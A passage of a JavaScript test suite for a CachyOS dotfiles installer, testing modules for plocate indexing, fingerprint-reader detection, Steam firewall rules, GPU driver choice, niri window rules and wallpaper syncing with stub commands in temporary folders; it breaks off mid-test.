// shell 5.80: the launcher's "@" file search reads plocate's database — filled at install, kept fresh by its timer
test("services: plocate's database is filled now and kept fresh (plocate-updatedb.timer)", () => {
    const out = runMod("services", {}, { plocate: "exit 0" });
    assert.match(out, /sudo updatedb/);
    assert.match(out, /sudo systemctl enable plocate-updatedb\.timer/);
});

// audit 7 R3#M4: updatedb skips bind mounts (PRUNE_BIND_MOUNTS) and a btrfs subvolume (@home) looks like
// one in mountinfo — "@" search found nothing under home on CachyOS's default btrfs layout
test("services: on btrfs, updatedb indexes subvolumes (PRUNE_BIND_MOUNTS = no), backed up first (audit 7)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-udb-"));
    try {
        const conf = path.join(d, "updatedb.conf");
        fs.writeFileSync(conf, 'PRUNE_BIND_MOUNTS = "yes"\nPRUNEPATHS = "/tmp"\n');
        const on = runMod("services", {}, { plocate: "exit 0", findmnt: "echo btrfs" }, { DOT_UPDATEDB_CONF: conf });
        assert.match(on, new RegExp("\\[dry-run\\] .*" + escRe(conf)), on);
        const off = runMod("services", {}, { plocate: "exit 0", findmnt: "echo ext4" }, { DOT_UPDATEDB_CONF: conf });
        assert.doesNotMatch(off, new RegExp(escRe(conf)));
        fs.writeFileSync(conf, 'PRUNE_BIND_MOUNTS = "no"\n');
        assert.doesNotMatch(runMod("services", {}, { plocate: "exit 0", findmnt: "echo btrfs" }, { DOT_UPDATEDB_CONF: conf }), new RegExp("ghi.*" + escRe(conf)), "already no: nothing written");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

// shell 5.84: fingerprint unlock needs fprintd — installed only when a reader is there
test("fingerprint: fprintd only with a fingerprint reader (by name or by a readers-only vendor)", () => {
    const usb = l => ({ lsusb: "cat <<'U'\nBus 001 Device 002: ID 046d:c52b Logitech, Inc. Unifying Receiver\n" + l + "\nU" });
    const NOSYS = { DOT_SYS: "/nonexistent", DOT_HWDB: "/nonexistent" };   // (the machine's own USB devices never count)
    assert.match(runMod("fingerprint", {}, usb("Bus 003 Device 004: ID 27c6:609c Shenzhen Goodix Technology Co.,Ltd."), NOSYS), /pkg_install fprintd python-gobject/);
    assert.match(runMod("fingerprint", {}, usb("Bus 003 Device 004: ID 06cb:00bd Synaptics, Inc. Prometheus MIS Touch Fingerprint Reader"), NOSYS), /pkg_install fprintd/);
    assert.doesNotMatch(runMod("fingerprint", {}, usb("Bus 003 Device 004: ID 06cb:0078 Synaptics, Inc. Touchpad"), NOSYS), /pkg_install fprintd/);
    assert.doesNotMatch(runMod("fingerprint", {}, usb(""), NOSYS), /pkg_install fprintd/);
});

// audit 7 R3#H2: usb.ids names only some readers — most ELAN (04f3) / Synaptics (06cb) ones show in lsusb
// as the vendor alone. libfprint's supported list (systemd's 60-autosuspend-fingerprint-reader.hwdb)
// against the plugged devices' ids in sysfs finds them; "Known unsupported devices" do not count.
// R4#F1: the module is "auto" — on only where a reader is.
test("fingerprint: a reader libfprint supports is found by its USB id, unnamed or not; detect() turns the module on (audit 7)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-fp-"));
    try {
        const hwdb = path.join(d, "fp.hwdb"), sys = path.join(d, "sys");
        fs.writeFileSync(hwdb, "# Supported by libfprint driver synaptics\nusb:v06CBp00F9*\n ID_AUTOSUSPEND=1\n\n# Supported by libfprint driver elan\nusb:v04F3p0C7E*\n\n# Known unsupported devices\nusb:v06CBp0081*\n");
        const dev = (name, v, p) => { const x = path.join(sys, "bus/usb/devices", name); fs.mkdirSync(x, { recursive: true }); fs.writeFileSync(path.join(x, "idVendor"), v + "\n"); fs.writeFileSync(path.join(x, "idProduct"), p + "\n"); };
        const plain = { lsusb: "echo 'Bus 003 Device 004: ID 06cb:00f9 Synaptics, Inc.'" };
        const env = { DOT_SYS: sys, DOT_HWDB: hwdb };
        const det = () => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/94-fingerprint.sh"; detect && echo on || echo off`], { encoding: "utf8", env: { ...process.env, ...env } }).stdout.trim();
        dev("usb1", "1d6b", "0002");
        assert.doesNotMatch(runMod("fingerprint", {}, plain, env), /pkg_install fprintd/, "no reader in sysfs, unnamed in lsusb");
        assert.equal(det(), "off");
        dev("1-3", "06cb", "00f9");
        assert.match(runMod("fingerprint", {}, plain, env), /pkg_install fprintd python-gobject/, "Synaptics 06cb:00f9 by id");
        assert.equal(det(), "on");
        fs.rmSync(path.join(sys, "bus/usb/devices/1-3"), { recursive: true });
        dev("1-4", "04f3", "0c7e");
        assert.match(runMod("fingerprint", {}, { lsusb: "echo 'Bus 003 Device 004: ID 04f3:0c7e Elan Microelectronics Corp.'" }, env), /pkg_install fprintd/, "ELAN 04f3:0c7e by id");
        fs.rmSync(path.join(sys, "bus/usb/devices/1-4"), { recursive: true });
        dev("1-5", "06cb", "0081");
        assert.doesNotMatch(runMod("fingerprint", {}, { lsusb: "echo 'Bus 003 Device 004: ID 06cb:0081 Synaptics, Inc.'" }, env), /pkg_install fprintd/, "known unsupported");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
    assert.match(fs.readFileSync(path.join(root, "modules/94-fingerprint.sh"), "utf8"), /^# default: auto$/m);
});

test("gaming: Steam's LAN ports (Remote Play, local transfers) are open to private networks only", () => {
    const out = runMod("gaming", { PKGS_GAMING: "" }, { ufw: "exit 0" });
    for (const net of ["192.168.0.0/16", "10.0.0.0/8", "172.16.0.0/12"]) assert.match(out, new RegExp(`sudo ufw allow from ${escRe(net)} to any app Steam`));
    assert.doesNotMatch(out, /ufw allow (to any )?app Steam|ufw allow 270/);
});

// audit 5 R3#3: on a card not recognised / GPU=none (a VM's virtio, a card 15-gpu skips) nothing had
// installed mesa/lib32-mesa: pacman --noconfirm picked the first provider for the gaming meta —
// mesa-git / lib32-mesa-git — which conflicts with the installed mesa, answered N: "could not
// install cachyos-gaming-meta". Without NVIDIA, mesa lib32-mesa come first in the same batch.
test("gaming: without NVIDIA (GPU=none / not recognised) mesa lib32-mesa come before the gaming meta (audit 5 R3#3)", () => {
    // audit 10 R3#2: mesa does not provide vulkan-driver — pacman still picked mesa-git for it on a card not
    // recognised. The Vulkan driver of the card comes first too: the vendor's, else lavapipe (vulkan-swrast).
    for (const [sets, fakes, vk] of [[{ GPU: "none" }, {}, "swrast"], [{ GPU: "auto" }, { lspci: "echo 'VGA compatible controller: Red Hat, Inc. Virtio 1.0 GPU'" }, "swrast"],
        [{ GPU: "amd" }, {}, "radeon"], [{ GPU: "intel" }, {}, "intel"]]) {
        const out = runMod("gaming", sets, { ufw: "exit 0", ...fakes });
        assert.match(out, new RegExp(`pkg_install mesa lib32-mesa vulkan-${vk} lib32-vulkan-${vk} cachyos-gaming-meta `), JSON.stringify(sets) + "\n" + out);
    }
    for (const [sets, fakes] of [[{ GPU: "nvidia" }, {}], [{ GPU: "auto" }, { lspci: "echo 'VGA compatible controller: NVIDIA Corporation AD104'" }]]) {
        const out = runMod("gaming", sets, { ufw: "exit 0", ...fakes });
        assert.match(out, /pkg_install cachyos-gaming-meta /, out);
        assert.doesNotMatch(out, /lib32-mesa/);
    }
    // nothing picked: nothing installed
    assert.doesNotMatch(runMod("gaming", { GPU: "none", PKGS_GAMING: "" }, { ufw: "exit 0" }), /pkg_install (mesa|cachyos-gaming)/);
});

test("codex: on a card not recognised a vulkan-driver (lavapipe) comes before chatgpt-desktop (audit 10 R3#2)", () => {
    const out = runMod("codex", { GPU: "none" }, { codex: "exit 1" });
    assert.match(out, /pkg_install vulkan-swrast chatgpt-desktop/, out);
    assert.match(runMod("codex", { GPU: "amd" }, { codex: "exit 1" }), /pkg_install vulkan-radeon chatgpt-desktop/);
    assert.match(runMod("codex", { GPU: "nvidia" }, { codex: "exit 1" }), /pkg_install chatgpt-desktop/);
});

// audit 6 R4#F4: the shell's Game HUD measures only games given the launch option by default
// (sell 4.30.1 R4#F1) — the module says how, so the first Steam session isn't left without FPS.
test("gaming: says how to turn on the Game HUD's FPS for a game (launch option / every game)", () => {
    const out = runMod("gaming", { GPU: "none" }, { ufw: "exit 0" });
    assert.match(out, /SELL_FPS=1 %command%/);
    assert.doesNotMatch(runMod("gaming", { GPU: "none", PKGS_GAMING: "" }, { ufw: "exit 0" }), /SELL_FPS/);
});

test("gpu: the VRAM profile leaves out what the driver's own profiles already cover (niri in nvidia-utils)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-nvp-"));
    try {
        const pkg = path.join(d, "limit-vram-usage"), ours = path.join(d, "50-ours.json");
        fs.writeFileSync(pkg, '{"rules":[{"pattern":{"op":"or","sub":[{ "feature": "procname", "matches": "firefox" },{ "feature": "procname", "matches": "niri" }]},"profile":"No VidMem Reuse"}]}');
        fs.writeFileSync(ours, '{"rules":[{"pattern":{"feature":"procname","matches":"niri"}}]}');
        const procs = (...f) => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/15-gpu.sh"; nvidia_vram_procs "$@"`, "x", ...f], { encoding: "utf8" }).stdout.trim().split(/\s+/).filter(Boolean);
        assert.deepEqual(procs(ours, ours, pkg), ["qs", "quickshell"]);
        assert.deepEqual(procs(ours, ours), ["niri", "qs", "quickshell"], "our own file doesn't count");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("base: a ~/.zshrc that only sources cachyos-zsh-config (removed with zsh) is moved aside; one with more stays", () => {
    const run = (text, sets = { REMOVE_ZSH: "remove" }) => {
        const h = fs.mkdtempSync(path.join(os.tmpdir(), "hd-zsh-"));
        fs.writeFileSync(path.join(h, ".zshrc"), text);
        const out = runMod("base", sets, {}, { HOME: h });
        fs.rmSync(h, { recursive: true, force: true });
        return out;
    };
    assert.match(run("source /usr/share/cachyos-zsh-config/cachyos-config.zsh\n"), /\[dry-run\] mv \S*\.zshrc/);
    assert.doesNotMatch(run("source /usr/share/cachyos-zsh-config/cachyos-config.zsh\n", {}), /mv \S*\.zshrc/, "zsh kept (default): its .zshrc too");
    assert.doesNotMatch(run("# mine\nsource /usr/share/cachyos-zsh-config/cachyos-config.zsh\nalias ll='ls -l'\n"), /mv \S*\.zshrc/);
});

test("niri: every variable of niri's environment {} also goes to systemd --user / D-Bus activation", () => {
    const misc = fs.readFileSync(path.join(root, "home/.config/niri/cfg/misc.kdl"), "utf8");
    const env = misc.slice(misc.indexOf("environment {"), misc.indexOf("}", misc.indexOf("environment {")));
    const keys = [...env.matchAll(/^\s*([A-Z][A-Z0-9_]+)\s+"/gm)].map(m => m[1]);
    assert.ok(keys.includes("QT_IM_MODULE"));
    const auto = fs.readFileSync(path.join(root, "home/.config/niri/cfg/autostart.kdl"), "utf8");
    const line = auto.split("\n").find(l => l.includes("dbus-update-activation-environment --systemd")) || "";
    for (const k of keys) assert.match(line, new RegExp(`\\b${k}\\b`), k);
});

test("home: the Firefox .desktop copy (GTK_IM_MODULE=wayland) follows the system one (a path unit), and goes with Firefox", () => {
    const h = fs.mkdtempSync(path.join(os.tmpdir(), "hd-fx-"));
    try {
        const r = spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/30-home.sh"; firefox_im_units`], { encoding: "utf8", env: { ...process.env, HOME: h, DOT_DRY: "0", PATH: "/nonexistent:" + process.env.PATH } });
        const u = path.join(h, ".config/systemd/user");
        const p = fs.readFileSync(path.join(u, "hoangducdt-firefox-im.path"), "utf8"), s = fs.readFileSync(path.join(u, "hoangducdt-firefox-im.service"), "utf8");
        assert.match(p, /^PathChanged=\/usr\/share\/applications\/firefox\.desktop$/m);
        assert.match(s, /^ExecStart=\/bin\/sh %h\/\.local\/share\/hoangducdt-dot\/firefox-im\.sh$/m);
        assert.doesNotMatch(s, /\$/, "no $ for systemd to expand");
        const sh = path.join(h, ".local/share/hoangducdt-dot/firefox-im.sh"), txt = fs.readFileSync(sh, "utf8");
        assert.match(txt, /GTK_IM_MODULE=wayland/);
        assert.match(txt, /rm -f/, "Firefox removed: the copy goes too");
        // run against a fake system file: the copy follows it
        const fake = path.join(h, "firefox.desktop"); fs.writeFileSync(fake, "[Desktop Entry]\nExec=/usr/lib/firefox/firefox %u\n");
        spawnSync("sh", ["-c", 'sed "s|/usr/share/applications/firefox.desktop|$T_FAKE|" "$T_SH" | sh'], { env: { ...process.env, HOME: h, T_FAKE: fake, T_SH: sh } });
        assert.match(fs.readFileSync(path.join(h, ".local/share/applications/firefox.desktop"), "utf8"), /^Exec=env GTK_IM_MODULE=wayland \/usr\/lib\/firefox\/firefox %u$/m);
        fs.rmSync(fake);
        spawnSync("sh", ["-c", 'sed "s|/usr/share/applications/firefox.desktop|$T_FAKE|" "$T_SH" | sh'], { env: { ...process.env, HOME: h, T_FAKE: fake, T_SH: sh } });
        assert.ok(!fs.existsSync(path.join(h, ".local/share/applications/firefox.desktop")));
        assert.equal(r.status, 0, r.stderr);
    } finally { fs.rmSync(h, { recursive: true, force: true }); }
    assert.match(runMod("home", {}, {}), /systemctl --user enable --now hoangducdt-firefox-im\.path/);
});

// giám sát A: quickshell (a repo binary) built on another Qt than the one installed warns "likely to
// cause crashes" at every start — a pacman hook says so when Qt is updated, with how to rebuild it
test("sell: a pacman hook checks quickshell's Qt after a Qt update; the check compares the built and installed Qt", () => {
    const out = runMod("sell", {}, {});
    assert.match(out, /hoangducdt-quickshell-qt\.hook/);
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-qsqt-"));
    try {
        const bin = path.join(d, "quickshell");
        const chk = (built, inst) => {
            fs.writeFileSync(bin, Buffer.concat([Buffer.from([0x7f, 0x45, 0, 1]), Buffer.from("x\0" + built + "\0Qt\0")]));
            fs.writeFileSync(path.join(d, "pacman"), `#!/bin/sh\necho "qt6-base ${inst}"\n`, { mode: 0o755 });
            return spawnSync("sh", [path.join(root, "scripts/quickshell-qt-check.sh"), bin], { encoding: "utf8", env: { ...process.env, PATH: d + ":" + process.env.PATH } });
        };
        assert.equal(chk("6.12.0", "6.12.0-1.1").stdout, "");
        const r = chk("6.12.0", "6.12.1-1.1");
        assert.match(r.stdout, /6\.12\.0[\s\S]*6\.12\.1/);
        assert.match(r.stdout, /rebuild-quickshell/);
        assert.equal(r.status, 0, "never fails the transaction");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

// giám sát B: the wallpaper repo is ~16 GB of images; a clone keeps them twice (.git + the files).
// Only the files stay (the commit noted in the state dir); an update downloads only when it changed,
// keeps the user's own files, and removes the repo's files that are gone upstream.
// audit 5 R3#2: the repo is ~16 GB and its clone needs ~32 GB on the way; no free space checked —
// a 40 GB VM disk went 100 % full, the modules after it failed quietly (ufw, printing…). A clone cut
// off in its checkout left ~/Pictures/.git (16 GB) and half the files. Now: not enough room → a
// soft failure naming the GB, nothing downloaded; a clone that fails → the folder it made removed.
test("wallpapers: too little free space → no clone, a warning with the GB; a failed first clone → its folder removed (audit 5 R3#2)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-wpdf-"));
    try {
        const home = path.join(d, "home"), pic = path.join(home, "Pictures"), bin = path.join(d, "bin"), log = path.join(d, "calls"), warn = path.join(d, "warn");
        fs.mkdirSync(home); fs.mkdirSync(bin);
        // df: AVAIL kB free; git: clone writes half a checkout then fails (exit 128)
        fs.writeFileSync(path.join(bin, "df"), `#!/bin/sh\necho "Filesystem 1024-blocks Used Available Capacity Mounted on"\necho "/dev/x 100000000 1 $AVAIL 1% /"\n`, { mode: 0o755 });
        fs.writeFileSync(path.join(bin, "git"), `#!/bin/bash\necho "git $*" >> "${log}"\n[ "$1" = clone ] || exit 0\nt="\${@: -1}"; mkdir -p "$t/.git" "$t/anime"; echo x > "$t/anime/a.jpg"\necho "fatal: write error: No space left on device" >&2; exit 128\n`, { mode: 0o755 });
        const go = (avail) => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; WALLPAPER_REPO="https://example.invalid/wp"; . "$T_ROOT/modules/85-wallpapers.sh"; main`],
            { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, HOME: home, DOT_DRY: "0", DOT_STATE: path.join(d, "state"), DOT_WARNFILE: warn, AVAIL: String(avail), WALLPAPER_NEED_GB: "40", DOT_LANG: "vi" } });
        // 5 GB free
        let r = go(5 * 1048576);
        assert.equal(r.status, 0, "the module goes on (warn): " + r.stderr);
        assert.ok(!fs.existsSync(log) || !/git clone/.test(fs.readFileSync(log, "utf8")), "never cloned");
        assert.match(fs.readFileSync(warn, "utf8"), /40 GB.*5 GB|5 GB.*40 GB/, fs.readFileSync(warn, "utf8"));
        // room enough, the clone fails half-way: the folder it made is gone, ~/Pictures empty again
        fs.rmSync(warn);
        r = go(100 * 1048576);
        assert.match(fs.readFileSync(log, "utf8"), /git clone/);
        assert.ok(!fs.existsSync(path.join(pic, ".git")), "no half clone left");
        assert.ok(!fs.existsSync(path.join(pic, "anime")));
        assert.match(r.stderr, /Không tải được hình nền/);
        // an update (files there, a commit noted) checks the room too
        fs.mkdirSync(pic, { recursive: true }); fs.writeFileSync(path.join(pic, "a.jpg"), "A");
        fs.mkdirSync(path.join(d, "state"), { recursive: true }); fs.writeFileSync(path.join(d, "state/wallpapers.rev"), "1".repeat(40) + "\n");
        fs.writeFileSync(path.join(bin, "git"), `#!/bin/bash\necho "git $*" >> "${log}"\n[ "$1" = ls-remote ] && { printf '%s\\tHEAD\\n' ${"2".repeat(40)}; exit 0; }\nexit 0\n`, { mode: 0o755 });
        fs.writeFileSync(log, ""); fs.rmSync(warn, { force: true });
        r = go(5 * 1048576);
        assert.doesNotMatch(fs.readFileSync(log, "utf8"), /git clone/);
        assert.match(fs.readFileSync(warn, "utf8"), /40 GB/);
        assert.equal(fs.readFileSync(path.join(pic, "a.jpg"), "utf8"), "A");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("wallpapers: no .git kept (half the space); update only when the repo changed; the user's files stay", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-wp-"));
    try {
        const repo = path.join(d, "repo"), home = path.join(d, "home"), pic = path.join(home, "Pictures");
        fs.mkdirSync(path.join(repo, "anime"), { recursive: true }); fs.mkdirSync(home);
        const git = (...a) => spawnSync("git", ["-C", repo, "-c", "user.name=t", "-c", "user.email=t@t", ...a], { encoding: "utf8" });
        git("init", "-q", "-b", "main");
        fs.writeFileSync(path.join(repo, "anime/a.jpg"), "A"); fs.writeFileSync(path.join(repo, "old.jpg"), "O");
        git("add", "-A"); git("commit", "-qm", "1");
        const go = () => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; WALLPAPER_REPO="file://$T_REPO"; . "$T_ROOT/modules/85-wallpapers.sh"; main`], { encoding: "utf8", env: { ...process.env, T_REPO: repo, HOME: home, DOT_DRY: "0", DOT_STATE: path.join(d, "state"), WALLPAPER_NEED_GB: "0" } });
        let r = go();
        assert.equal(r.status, 0, r.stdout + r.stderr);
        assert.equal(fs.readFileSync(path.join(pic, "anime/a.jpg"), "utf8"), "A");
        assert.ok(!fs.existsSync(path.join(pic, ".git")), "no .git");
        fs.writeFileSync(path.join(pic, "mine.png"), "M");                        // the user's own
        r = go();
        assert.match(r.stdout, /mới nhất/, r.stdout + r.stderr);
        fs.writeFileSync(path.join(repo, "anime/b.jpg"), "B"); fs.writeFileSync(path.join(repo, "anime/a.jpg"), "A2"); fs.rmSync(path.join(repo, "old.jpg"));
        git("add", "-A"); git("commit", "-qm", "2");
        r = go();
        assert.equal(r.status, 0, r.stdout + r.stderr);
        assert.equal(fs.readFileSync(path.join(pic, "anime/b.jpg"), "utf8"), "B");
        assert.equal(fs.readFileSync(path.join(pic, "anime/a.jpg"), "utf8"), "A2");
        assert.ok(!fs.existsSync(path.join(pic, "old.jpg")), "gone upstream → gone");
        assert.equal(fs.readFileSync(path.join(pic, "mine.png"), "utf8"), "M");
        assert.deepEqual(fs.readdirSync(pic).filter(f => f.startsWith(".")), [], "nothing left over");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("wallpapers: a clone made before (with .git) becomes plain files when it has nothing of the user's", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-wp2-"));
    try {
        const repo = path.join(d, "repo"), home = path.join(d, "home"), pic = path.join(home, "Pictures");
        fs.mkdirSync(repo); fs.mkdirSync(home);
        const git = (dir, ...a) => spawnSync("git", ["-C", dir, "-c", "user.name=t", "-c", "user.email=t@t", ...a], { encoding: "utf8" });
        git(repo, "init", "-q", "-b", "main"); fs.writeFileSync(path.join(repo, "a.jpg"), "A"); git(repo, "add", "-A"); git(repo, "commit", "-qm", "1");
        spawnSync("git", ["clone", "-q", "--depth", "1", "file://" + repo, pic]);
        const go = () => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; WALLPAPER_REPO="file://$T_REPO"; . "$T_ROOT/modules/85-wallpapers.sh"; main`], { encoding: "utf8", env: { ...process.env, T_REPO: repo, HOME: home, DOT_DRY: "0", DOT_STATE: path.join(d, "state"), WALLPAPER_NEED_GB: "0" } });
        let r = go();
        assert.equal(r.status, 0, r.stdout + r.stderr);
        assert.ok(!fs.existsSync(path.join(pic, ".git")));
        assert.equal(fs.readFileSync(path.join(pic, "a.jpg"), "utf8"), "A");
        // a clone with the user's own change keeps its .git
        fs.rmSync(pic, { recursive: true }); fs.rmSync(path.join(d, "state"), { recursive: true });
        spawnSync("git", ["clone", "-q", "--depth", "1", "file://" + repo, pic]);
        fs.writeFileSync(path.join(pic, "a.jpg"), "changed");
        r = go();
        assert.ok(fs.existsSync(path.join(pic, ".git")), r.stdout + r.stderr);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

// windows rounded by default, like the shell (its own sell-layout.kdl rule, written once Settings has
// niri settings, comes after this file and wins); games and Windows tools keep square corners
test("niri rules: every window rounded by default; games / Windows tools set back to square after it", () => {
    const t = fs.readFileSync(path.join(root, "home/.config/niri/cfg/rules.kdl"), "utf8").replace(/\/\/.*$/gm, "");
    const rules = [...t.matchAll(/window-rule \{([\s\S]*?)\n\}/g)].map(m => m[1]);
    const all = rules.findIndex(r => !/\b(match|exclude)\b/.test(r) && /geometry-corner-radius ([1-9]\d*)/.test(r) && /clip-to-geometry true/.test(r));
    assert.ok(all >= 0, "a rule for every window with a radius > 0");
    const game = rules.findIndex(r => /steam_app_/.test(r) && /geometry-corner-radius 0/.test(r));
    assert.ok(game > all, "the square-corner rules come after it");
});

// a thin focus ring (niri's own 4 px is heavy next to the shell's thin outlines); the shell's
// Settings → Cửa sổ writes its own width after this file
test("niri layout: the focus ring is thin by default (2 px)", () => {
    const t = fs.readFileSync(path.join(root, "home/.config/niri/cfg/layout.kdl"), "utf8");
    assert.match(t, /focus-ring \{\s*width 2\s*\}/);
});

// audit 3 R4#2/R3#4 (sell 4.16.1): what the install can't do (a sign-in…) is left for the shell to
// show — its id in the state folder, once; nothing written in a dry run
test("next_step: the id once in the state folder; not in a dry run", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-ns-"));
    try {
        const sh = (code, dry) => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; ${code}`], { encoding: "utf8", env: { ...process.env, HOME: d, XDG_STATE_HOME: "", DOT_DRY: dry ? "1" : "0" } });
        const f = path.join(d, ".local/state/hoangducdt-dot/next-steps");
        sh("next_step gh-login", true);
        assert.ok(!fs.existsSync(f));
        const r = sh("next_step gh-login; next_step ollama-model; next_step gh-login; next_step 'bad id'");
        assert.equal(fs.readFileSync(f, "utf8"), "gh-login\nollama-model\n", r.stderr);
    } finally { fs.rmSync(d, { recursive: true }); }
});

test("wallpapers: an update whose copy fails is tried again next time (the new commit noted only once in), the download removed, a warning kept (audit 3 R1#3)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-wp3-"));
    try {
        const repo = path.join(d, "repo"), home = path.join(d, "home"), pic = path.join(home, "Pictures"), bin = path.join(d, "bin"), warn = path.join(d, "warn");
        fs.mkdirSync(repo); fs.mkdirSync(home); fs.mkdirSync(bin);
        const git = (...a) => spawnSync("git", ["-C", repo, "-c", "user.name=t", "-c", "user.email=t@t", ...a], { encoding: "utf8" });
        git("init", "-q", "-b", "main"); fs.writeFileSync(path.join(repo, "a.jpg"), "A"); git("add", "-A"); git("commit", "-qm", "1");
        const go = (extraPath) => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; WALLPAPER_REPO="file://$T_REPO"; . "$T_ROOT/modules/85-wallpapers.sh"; main`], { encoding: "utf8", env: { ...process.env, T_REPO: repo, PATH: (extraPath ? bin + ":" : "") + process.env.PATH, HOME: home, DOT_DRY: "0", DOT_STATE: path.join(d, "state"), DOT_WARNFILE: warn, WALLPAPER_NEED_GB: "0" } });
        assert.equal(go().status, 0);
        fs.writeFileSync(path.join(repo, "b.jpg"), "B"); git("add", "-A"); git("commit", "-qm", "2");
        fs.writeFileSync(path.join(bin, "cp"), '#!/bin/sh\ncase "$*" in *-al*) exit 1 ;; esac\nexec /usr/bin/cp "$@"\n', { mode: 0o755 });
        let r = go(true);
        assert.equal(r.status, 0, r.stdout + r.stderr);
        assert.ok(!fs.existsSync(path.join(pic, "b.jpg")));
        assert.ok(!fs.existsSync(path.join(pic, ".wallpapers.part")), "the download is not left behind");
        assert.ok(fs.existsSync(warn) && fs.readFileSync(warn, "utf8").length > 0, "a warning the summary shows");
        r = go();
        assert.doesNotMatch(r.stdout, /mới nhất/, "not 'up to date': the copy never went in");
        assert.equal(fs.readFileSync(path.join(pic, "b.jpg"), "utf8"), "B");
        assert.match(go().stdout, /mới nhất/);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("sell --update: optional groups added to the shell since the last install are installed; the ones known before are left as the user has them (audit 3 R3#5)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-sellg-"));
    try {
        const sell = path.join(d, "sell"), up = path.join(d, "up"), state = path.join(d, "state"), log = path.join(d, "args.log");
        fs.mkdirSync(path.join(up, "scripts"), { recursive: true });
        const g = (cwd, ...a) => spawnSync("git", ["-C", cwd, "-c", "user.name=t", "-c", "user.email=t@t", ...a], { encoding: "utf8" });
        // (the shell's upstream: the module runs its installer from a root-owned copy of the clone's
        // commit, fetched from SELL_REPO — audit 9 R2-H1; a fake sudo, the copy under the test's folder)
        const inst = groups => { fs.writeFileSync(path.join(up, "scripts/install.sh"), `[ "$1" = --list ] && { printf '${groups.map(x => x + "\\t1\\td").join("\\n")}\\n'; exit 0; }\necho "$*" >> "${log}"\n`); g(up, "add", "-A"); g(up, "commit", "-qm", groups.join(" ")); };
        g(d, "init", "-q", "-b", "main", up); fs.writeFileSync(path.join(up, "scripts/link.sh"), ":\n"); inst(["record", "input", "fingerprint", "onedrive"]); g(d, "clone", "-q", up, sell);
        const bin = path.join(d, "bin"); fs.mkdirSync(bin); fs.writeFileSync(path.join(bin, "sudo"), '#!/bin/sh\nexec "$@"\n', { mode: 0o755 });
        fs.mkdirSync(path.join(d, "run"));
        // (DOT_REPO not a repo: this checkout's own release tag, when HEAD has one, would pin the shell to it)
        const go = env => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/20-sell.sh"; quickshell_qt_hook() { :; }; main`], { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, HOME: d, SELL_DIR: sell, SELL_REPO: up, SELL_REF: "", DOT_REPO: path.join(d, "nogit"), DOT_SEAL_BASE: path.join(d, "run"), DOT_STATE: state, DOT_DRY: "0", ...env } });
        let r = go({});                                   // the install: every group but fingerprint / onedrive (modules 94, 76)
        assert.equal(r.status, 0, r.stdout + r.stderr);
        inst(["record", "input", "fingerprint", "onedrive", "codes"]);   // a group added later
        r = go({ DOT_UPDATE: "1" });
        assert.equal(r.status, 0, r.stdout + r.stderr);
        r = go({ DOT_UPDATE: "1" });                      // nothing new any more
        const calls = fs.readFileSync(log, "utf8").trim().split("\n");
        assert.match(calls[0], /--groups record,input(\s|$)/, "fprintd only with a reader (audit 8 R3-L3); OneDrive only when picked");
        assert.match(calls[1], /--groups codes(\s|$)/);
        assert.match(calls[2], /--groups none/);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

// (audit 4 R2#11: the install starts the root service — qs_rebuild_now — never makepkg itself)
test("sell: the background rebuild already running (a oneshot is \"activating\" while it runs) → no second one at install time (audit 5 R3#12)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-qsqt3-"));
    try {
        const qs = path.join(d, "quickshell"), ran = path.join(d, "ran"), rb = path.join(d, "rebuild.sh");
        fs.writeFileSync(qs, Buffer.concat([Buffer.from([0x7f, 0x45, 0, 1]), Buffer.from("x\0" + "6.12.0" + "\0Qt\0")]));
        fs.writeFileSync(path.join(d, "pacman"), '#!/bin/sh\necho "qt6-base 6.12.1-1.1"\n', { mode: 0o755 });
        // systemd's answers for a oneshot service while it runs
        fs.writeFileSync(path.join(d, "systemctl"), '#!/bin/sh\ncase "$*" in *is-active*) echo activating; exit 3 ;; *show*ActiveState*) echo activating ;; esac\n', { mode: 0o755 });
        fs.writeFileSync(rb, `touch "${ran}"\n`);
        const r = spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/20-sell.sh"; root_write() { cat > /dev/null; }; as_root() { :; }; qs_rebuild_now() { bash "$DOT_QS_REBUILD"; }; quickshell_qt_hook`], { encoding: "utf8", env: { ...process.env, PATH: d + ":" + process.env.PATH, DOT: root, SELL_QS_BIN: qs, DOT_QS_REBUILD: rb, DOT_DRY: "0", XDG_STATE_HOME: path.join(d, "state") } });
        assert.equal(r.status, 0, r.stderr);
        assert.match(r.stdout, /đang được build lại ở nền/);
        assert.ok(!fs.existsSync(ran), "no second rebuild");
